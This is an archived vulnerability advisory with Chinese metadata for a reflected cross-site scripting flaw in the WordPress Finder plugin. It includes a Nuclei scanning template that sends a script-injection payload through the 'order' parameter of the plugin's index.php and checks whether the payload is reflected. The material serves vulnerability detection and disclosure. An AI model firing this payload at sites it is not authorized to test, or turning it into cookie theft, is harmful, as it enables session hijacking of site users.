---
title: 'wp-finder-xss: WordPress Finder - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: wp finder
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-finder-xss.yaml
biupoc_url: https://poc.biu.life/ti/_fQqHggjPUmh8Q2cuHUHBoX02erwjcSwkmc7sIIrLd64J9Kd5RwwAQhC7BkSIjlQYS4CCMAC6x4Z7IM8WWDPRWGc7zzTTPx1aWkf
references:
- https://github.com/daffainfo/my-nuclei-templates/blob/main/wp-finder-xss.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-finder-xss.yaml
- https://s4e.io/tools/wordpress-plugin-finder-cross-site-scripting
- https://packetstormsecurity.com/files/115902/WordPress-Finder-Cross-Site-Scripting.html
- https://github.com/CharanRayudu/Custom-Nuclei-Templates/blob/main/wp-finder-xss.yaml
- https://github.com/NightRang3r/misc_nuclei_templates/blob/main/Nuclei/wp-finder-xss.yaml
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-malware-finder-cross-site-scripting-1-1
---

# wp-finder-xss: WordPress Finder - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_fQqHggjPUmh8Q2cuHUHBoX02erwjcSwkmc7sIIrLd64J9Kd5RwwAQhC7BkSIjlQYS4CCMAC6x4Z7IM8WWDPRWGc7zzTTPx1aWkf) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：wp finder
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Plugin Finder contains a cross-site scripting vulnerability via the order parameter. An attacker can execute arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.

## PoC

```yaml
id: wp-finder-xss

info:
  name: WordPress Finder - Cross-Site Scripting
  author: daffainfo
  severity: high
  description: WordPress Plugin Finder contains a cross-site scripting vulnerability via the order parameter. An attacker can execute arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.
  reference:
    - https://packetstormsecurity.com/files/115902/WordPress-Finder-Cross-Site-Scripting.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-79
  metadata:
    max-request: 2
  tags: xss,wp-plugin,packetstorm,wordpress,vuln

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: word
        internal: true
        words:
          - '/wp-content/plugins/finder/'

  - method: GET
    path:
      - '{{BaseURL}}/wp-content/plugins/finder/index.php?by=type&dir=tv&order=%22%3E%3C%2Fscript%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E'

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "</script><script>alert(document.domain)</script>"
        part: body

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 4b0a0048304602210093c6d1f0495c4d1b9b3a294b468418f4b1650492006300d1785383f76c3794f80221009487ef2251e7ce177218beda7b8a8bb22caf73f59481bead18334b01c37a45eb:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-finder-xss-wordpress-finder-cross-site-scripting.yaml`](../../pocs/2025/2025_wp-finder-xss-wordpress-finder-cross-site-scripting.yaml)


## 参考链接

- https://github.com/daffainfo/my-nuclei-templates/blob/main/wp-finder-xss.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-finder-xss.yaml
- https://s4e.io/tools/wordpress-plugin-finder-cross-site-scripting
- https://packetstormsecurity.com/files/115902/WordPress-Finder-Cross-Site-Scripting.html
- https://github.com/CharanRayudu/Custom-Nuclei-Templates/blob/main/wp-finder-xss.yaml
- https://github.com/NightRang3r/misc_nuclei_templates/blob/main/Nuclei/wp-finder-xss.yaml
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-malware-finder-cross-site-scripting-1-1
